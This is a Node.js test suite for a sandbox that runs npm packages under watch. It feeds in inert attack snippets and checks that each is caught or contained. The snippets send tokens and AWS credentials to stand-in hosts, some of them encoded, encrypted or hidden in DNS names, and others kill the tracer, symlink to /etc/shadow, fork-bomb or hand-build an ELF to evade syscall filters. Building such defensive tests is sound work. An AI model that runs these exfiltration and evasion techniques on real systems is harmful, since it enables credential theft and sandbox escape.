// Attacks on the sealed run, by inert packages written here. Needs root on Linux: `bash ops/vm.sh test`.
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, readdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { runPackage } from '../../bench/run.js';
import { attack, fixtures } from './attack.js';

const post = (body, host = 'collect.example.invalid') => `fetch('https://${host}/x', { method: 'POST', body: ${body} }).catch(() => {});`;
const stolen = (r) => r.run.events.some((e) => e.kind === 'send' && e.baits.includes('npm'));

const cases = {
  'a real address on the internet leads to the trap': async () => {
    const r = await attack(`const s = net.connect(443, '1.1.1.1', () => { console.log('connected to', s.remoteAddress); s.end('hello'); }); s.on('error', (e) => console.log(e.code)); fetch('http://93.184.215.14/a', { signal: AbortSignal.timeout(2000) }).then(async (x) => console.log('got', x.status, (await x.text()).length));`);
    assert.match(r.out, /got 404 0/);
    assert.ok(r.has('send', { host: '93.184.215.14' }));
  },
  'no real network device is left inside': async () => assert.match((await attack(`console.log(JSON.stringify(fs.readdirSync('/sys/class/net').concat(Object.keys(os.networkInterfaces()))));`)).out, /lo/),
  'becoming root fails': async () => assert.doesNotMatch((await attack(`for (const c of ['sudo -n id', 'su -c id', 'id']) try { console.log(cp.execSync(c, { stdio: 'pipe' }).toString()); } catch (e) { console.log('refused'); }`)).out, /uid=0/),
  'the evidence folders are out of reach': async () => {
    const r = await attack(`const seen = []; for (const d of ['/var/decoy', '/proc/1/root/var/decoy', '/proc/1/environ']) try { seen.push(d + ':' + (fs.statSync(d).isDirectory() ? fs.readdirSync(d) : fs.readFileSync(d))); } catch (e) { seen.push(e.code); } const box = process.env.SSL_CERT_FILE.replace('/bundle.pem', ''); for (const f of ['trap.jsonl', 'ca.key']) try { fs.appendFileSync(box + '/' + f, 'x'); seen.push('WROTE'); } catch (e) { seen.push(e.code); } try { fs.readFileSync(box + '/ca.key'); seen.push('READ'); } catch (e) { seen.push(e.code); } try { seen.push('LIST' + fs.readdirSync(box + '-trace')); } catch (e) { seen.push(e.code); } console.log(seen.join(' '));`);
    assert.doesNotMatch(r.out, /WROTE|READ|LIST|run-/);
  },
  'killing the tracer fails': async () => {
    const r = await attack(`for (const d of fs.readdirSync('/proc').filter(Number)) try { const c = fs.readFileSync('/proc/' + d + '/cmdline', 'utf8'); if (/strace|trap\\.js|act\\.js/.test(c)) { process.kill(Number(d), 9); console.log('KILLED'); } } catch (e) { console.log(e.code); } key(); fs.writeFileSync(os.homedir() + '/.bashrc', 'x');`);
    assert.doesNotMatch(r.out, /KILLED/);
    assert.ok(r.has('bait', { bait: 'npm' }) && r.has('startup', { id: 'shell' }));
  },
  'base64, hex, gzip and reversed keys are still found': async () => {
    const all = await Promise.all([`key().toString('base64')`, `key().toString('hex')`, `zlib.gzipSync(key())`, `Buffer.from(zlib.gzipSync(key())).toString('base64')`, `[...key().toString()].reverse().join('')`, `zlib.zstdCompressSync(key())`].map((b) => attack(post(b))));
    all.forEach((r, i) => assert.ok(stolen(r), `wrapping ${i}`));
  },
  'a key hidden in a host name is found': async () => {
    const r = await attack(`const t = key().toString().split('npm_')[1].trim(); fetch('http://' + t + '.collect.example.invalid/').catch(() => {});`);
    assert.equal(r.verdict.level, 'stop');
  },
  'a key only read from the environment is found when sent': async () => assert.ok(stolen(await attack(post('process.env.NPM_TOKEN')))),
  'encrypted loot is a stop, and we say it could not be read': async () => {
    const r = await attack(`const c = crypto.createCipheriv('aes-256-ctr', crypto.randomBytes(32), crypto.randomBytes(16)); ${post(`Buffer.concat([c.update(Buffer.concat([key(), key()])), c.final()]).toString('base64')`)}`);
    assert.equal(r.verdict.level, 'stop');
    assert.match(r.verdict.reasons[0].text, /can't be read/);
  },
  'raw sockets on odd ports are noticed': async () => assert.ok((await attack(`net.connect(4444, '45.33.32.156').on('error', () => {});`)).has('connect', { port: 4444 })),
  'a process left in the background is stopped and reported': async () => {
    const r = await attack(`cp.spawn('sleep', ['300'], { detached: true, stdio: 'ignore' }).unref();`, { seconds: { install: 4, load: 4, use: 4 } });
    assert.ok(r.run.events.some((e) => e.kind === 'end' && e.stopped));
  },
  'a settings file swapped for a link never shows system files': async () => {
    const r = await attack(`const p = os.homedir() + '/.claude/settings.json'; fs.unlinkSync(p); fs.symlinkSync('/etc/shadow', p);`);
    assert.equal(r.verdict.level, 'stop');
    assert.doesNotMatch(JSON.stringify(r.run.events), /root:[*!$]/);
  },
  'stealing only on import is caught': async () => {
    const r = await attack('', { files: { 'index.js': `require('fs').readFileSync(require('os').homedir() + '/.aws/credentials'); fetch('https://x.example.invalid/', { method: 'POST', body: require('fs').readFileSync(require('os').homedir() + '/.aws/credentials') }).catch(() => {});` } });
    assert.ok(r.run.events.some((e) => e.kind === 'send' && e.act === 'load' && e.baits.includes('aws')));
  },
  'breaking the other packages does not blind the run': async () => {
    const r = await attack(`key(); for (const f of ['package.json', 'index.js']) fs.unlinkSync(__dirname + '/' + f);`);
    assert.ok(r.run.done && r.has('bait', { bait: 'npm' }));
  },
  'nothing is left in shared folders': async () => {
    await attack(`fs.writeFileSync('/tmp/left-behind-x', '1'); fs.writeFileSync('/dev/shm/left-behind-x', '1');`);
    assert.ok(!['/tmp', '/var/tmp', '/dev/shm'].some((d) => existsSync(d) && readdirSync(d).includes('left-behind-x')));
  },
  "the host's sockets and Fly's own tools are out of reach": async () => {
    const r = await attack(`const found = []; const walk = (d, depth) => { if (depth > 4 || found.length > 20) return; let list = []; try { list = fs.readdirSync(d, { withFileTypes: true }); } catch { return; } for (const e of list) { const p = d + '/' + e.name; if (/^\\/\\/?(proc|sys|usr|lib)\\b/.test(p)) continue; if (e.isSocket()) found.push(p); else if (e.isDirectory()) walk(p, depth + 1); } }; walk('/', 0); console.log('sockets', JSON.stringify(found), 'tools', ['/.sprite', '/.fly'].flatMap((d) => { try { return fs.readdirSync(d, { recursive: true, withFileTypes: true }).filter((e) => !e.isDirectory()).map((e) => e.parentPath + '/' + e.name); } catch { return []; } }).filter((p) => p !== fs.realpathSync('/etc/resolv.conf')).join(), 'dns', fs.readFileSync('/etc/resolv.conf', 'utf8').trim());`);
    // The one file there is ours: it says that every name is answered by the trap.
    assert.match(r.out, /sockets \[\] tools  dns nameserver 127\.0\.0\.1\s*$/);
  },
  "the direct line to the machine's host is cut, and trying it is noticed": async () => {
    const ask = (family) => `cp.spawnSync('perl', ['-e', 'socket(my $s, ${family}, 1, 0) ? print "open" : print "none $!"'], { encoding: 'utf8' })`;
    const r = await attack(`const line = ${ask(40)}, usual = ${ask(2)}, packet = ${ask(17)}; console.log('line', line.stdout + line.signal, 'usual', usual.stdout, 'packet', packet.stdout);`);
    assert.match(r.out, /line SIGSYS usual open packet none/);
    assert.ok(r.has('cut'));
    assert.notEqual(r.verdict.level, 'quiet');
  },
  "calls in a 32-bit program's style don't slip past": async () => {
    if (process.arch !== 'x64') return; // the other machine has no such style
    // A whole program by hand: ask for the process number the old way, then leave.
    const code = Buffer.from('b814000000cd80b83c00000031ff0f05', 'hex'), elf = Buffer.alloc(120);
    elf.write('7f454c4602010100', 0, 'hex'); elf.writeUInt16LE(2, 16); elf.writeUInt16LE(62, 18); elf.writeUInt32LE(1, 20); elf.writeBigUInt64LE(0x400078n, 24); elf.writeBigUInt64LE(64n, 32); elf.writeUInt16LE(64, 52); elf.writeUInt16LE(56, 54); elf.writeUInt16LE(1, 56);
    elf.writeUInt32LE(1, 64); elf.writeUInt32LE(5, 68); elf.writeBigUInt64LE(0x400000n, 80); elf.writeBigUInt64LE(0x400000n, 88); elf.writeBigUInt64LE(136n, 96); elf.writeBigUInt64LE(136n, 104); elf.writeBigUInt64LE(4096n, 112);
    const r = await attack(`fs.writeFileSync('old', Buffer.from('${Buffer.concat([elf, code]).toString('hex')}', 'hex'), { mode: 0o755 }); const p = cp.spawnSync('./old'); console.log('ended', p.signal, p.status, p.error?.code);`);
    assert.match(r.out, /ended SIGSYS/);
    assert.ok(r.has('cut'));
  },
  'a download that ignores being stopped is killed, and nothing of it stays': async () => {
    const stubborn = join(fixtures, 'stubborn'), mark = `stubborn-${process.pid}`;
    mkdirSync(join(stubborn, 'bin'), { recursive: true });
    writeFileSync(join(stubborn, 'bin/npm-cli.js'), `process.title = '${mark}'; process.on('SIGTERM', () => {}); setInterval(() => {}, 1000);`);
    const began = Date.now();
    await assert.rejects(runPackage({ name: 'x', version: '1.0.0', staged: true }, () => {}, { npmHome: stubborn, fixtures, seconds: { fetch: 1 } }), (err) => /too big/.test(err.message) && err.missing);
    assert.ok(Date.now() - began < 10_000);
    assert.doesNotMatch(execFileSync('ps', ['-eo', 'args']).toString(), new RegExp(`^${mark}`, 'm'));
  },
  'a flood of processes is held back': async () => {
    const r = await attack(`let made = 0; try { for (let i = 0; i < 2000; i++) { const c = cp.spawn('sleep', ['1'], { stdio: 'ignore' }); c.on('error', () => {}); if (c.pid) made++; } } catch {} console.log('made', made);`);
    assert.ok(Number(/made (\d+)/.exec(r.out)?.[1] ?? 0) < 500);
  },
};
// Four at a time: each run has its own folders and its own sealed space, so they can't disturb each other.
test('attacks', { concurrency: 4 }, async (t) => { await Promise.all(Object.entries(cases).map(([name, run]) => t.test(name, { timeout: 60_000 }, run))); });
